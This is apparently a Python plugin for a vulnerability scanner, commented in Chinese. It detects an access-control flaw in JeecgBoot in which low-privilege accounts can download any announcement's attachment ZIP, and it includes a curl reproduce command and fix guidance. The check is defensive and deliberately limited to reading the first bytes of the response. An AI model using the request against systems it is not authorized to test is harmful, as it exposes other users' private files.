# -*- coding: utf-8 -*-
"""CVE-2026-108676：JeecgBoot 公告附件 ZIP 越权下载

漏洞
====
JeecgBoot ≤3.9.5 的 `/sys/annountCement/downLoadFiles?id=<公告ID>` 没有权限/收件人/
发布状态校验，任意已登录低权账号可下载任意公告的附件 ZIP（含草稿/他人公告）。

安全边界
========
只发 GET，只读取响应前几个字节判断是否为 ZIP；**不保存、不解压、不输出公告内容**。
"""

from __future__ import annotations

import json

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from core.http import join_url
from core.lowpriv import resolve_surface_account
from lib.colors import no, ok
from lib.jeecg_auth import login_token
from lib.output import emit
from plugins.base import PluginBase

PATH = "/sys/annountCement/downLoadFiles"
PREFIXES = ("/jeecg-boot", "")
DENIED_HINTS = ("没有权限", "未登录", "请登录", "unauthorized", "forbidden")


def _parse_json(text):
    try:
        return json.loads(text or "")
    except (ValueError, TypeError):
        return None


def _is_denied(resp) -> bool:
    if getattr(resp, "status_code", 0) in (401, 403):
        return True
    body = _parse_json(getattr(resp, "text", ""))
    if isinstance(body, dict) and body.get("code") in (401, 403, 510):
        return True
    text = (getattr(resp, "text", "") or "").lower()
    return any(h in text for h in DENIED_HINTS)


def _is_zip(resp) -> bool:
    if getattr(resp, "status_code", 0) != 200:
        return False
    content = getattr(resp, "content", b"") or b""
    if content.startswith(b"PK"):
        return True
    # 某些客户端只保存 text；ZIP 的前两个字节在 text 中可能不可打印
    return False


class JeecgAnnouncementFileReadPlugin(PluginBase):
    name = "JeecgBoot 公告附件 ZIP 越权"
    cve = "CVE-2026-108676"
    cve_published = "2026-10-11"
    source = "NVD"
    severity = "low"
    category = "vuln"
    affected_versions = "<=3.9.5"
    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N"
    compliance = "等保2.0:8.1.3;OWASP:A01:2021"
    vuln_type = "auth"
    description = (
        "JeecgBoot <=3.9.5 的 /sys/annountCement/downLoadFiles 缺少权限/收件人校验，"
        "低权账号可下载任意公告附件 ZIP（CVE-2026-108676）"
    )
    fix = "升级 JeecgBoot 至 3.9.6+；下载前校验公告发布状态与收件人；附件加短期签名"
    fix_detail = (
        "【升级方案】升级 JeecgBoot 至 3.9.6+（补权限注解）\n"
        "【代码修复】downLoadFiles 校验当前用户是否为公告收件人、公告是否已发布；\n"
        "  草稿/他人公告一律拒绝\n"
        "【最小化】附件使用短期签名 URL，不暴露公告 ID 枚举\n"
        "【合规】OWASP A01:2021 失效的访问控制；等保 2.0 8.1.3"
    )
    reproduce = (
        "# 低权账号下载公告附件（只读，不保存）：\n"
        'curl -i "http://target/jeecg-boot/sys/annountCement/downLoadFiles?id=1" \\\n'
        '  -H "X-Access-Token: <低权 token>"\n'
        "# 预期（漏洞版）：200 + Content-Type application/force-download + PK 开头 ZIP\n"
        '# 预期（修复版）：200 + {"code":510,"message":"没有权限"} 或 401/403'
    )

    def verify(self, target, session):
        last_url = join_url(target, PATH)
        account = resolve_surface_account(session)
        saw_wall = False

        for prefix in PREFIXES:
            url = join_url(target, f"{prefix}{PATH}")
            last_url = url
            resp = self._raw(session, target, f"{prefix}{PATH}", {"id": "1"})
            if resp is None:
                continue
            if _is_zip(resp):
                emit(ok("存在 JeecgBoot 公告附件 ZIP 越权（未登录）"))
                return self._hit(url, resp, authenticated=False)
            if _is_denied(resp):
                saw_wall = True
                break

        if not saw_wall:
            emit(no("JeecgBoot 公告附件 ZIP 越权（未发现接口）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="未发现可识别的公告附件接口（404/路径不同），无法判定",
                unknown_reason=UnknownReason.ENDPOINT_ABSENT.value,
            )
        if not account:
            emit(no("JeecgBoot 公告附件 ZIP 越权（缺少低权账号）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="接口要求登录；未提供 --surface-account 低权账号，无法安全验证",
                unknown_reason=UnknownReason.NO_LOWPRIV.value,
            )

        token, _ = login_token(session, target, account[0], account[1])
        if not token:
            emit(no("JeecgBoot 公告附件 ZIP 越权（低权登录失败）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="低权账号登录失败，无法验证",
                unknown_reason=UnknownReason.AUTH_WALL.value,
            )
        headers = {"X-Access-Token": token}
        for prefix in PREFIXES:
            url = join_url(target, f"{prefix}{PATH}")
            last_url = url
            resp = self._raw(session, target, f"{prefix}{PATH}", {"id": "1"}, headers)
            if resp is None:
                continue
            if _is_zip(resp):
                emit(ok("存在 JeecgBoot 公告附件 ZIP 越权（低权账号）"))
                return self._hit(url, resp, authenticated=True)
            if _is_denied(resp):
                emit(no("不存在 JeecgBoot 公告附件 ZIP 越权"))
                return ScanResult(
                    kind="vuln",
                    name=self.name,
                    status=STATUS_SAFE,
                    url=url,
                    evidence="低权账号下载公告附件被拒绝（401/403 或 code 510）",
                )
        return ScanResult(
            kind="vuln",
            name=self.name,
            status=STATUS_UNKNOWN,
            url=last_url,
            evidence="低权账号访问返回非 ZIP/空响应（可能公告无附件或已修复），无法判定",
            unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
        )

    def _hit(self, url: str, resp, authenticated: bool) -> ScanResult:
        size = len(getattr(resp, "content", b"") or b"")
        evidence = f"低权账号下载公告附件 ZIP（{size} 字节，未保存/未解压）"
        if not authenticated:
            evidence = f"未登录下载公告附件 ZIP（{size} 字节，未保存/未解压）"
        return ScanResult(
            kind="vuln",
            name=self.name,
            severity=self.severity,
            status=STATUS_CONFIRMED,
            url=url,
            evidence=evidence,
            fix=self.fix,
            extra={
                "vuln_type": "auth",
                "plugin_name": "jeecg_announcement_file_read",
                "cve": self.cve,
                "authenticated": authenticated,
            },
        )

    @staticmethod
    def _raw(session, target, path, params, headers=None):
        try:
            return session.get(join_url(target, path), params=params, headers=headers or None)
        except Exception:
            return None
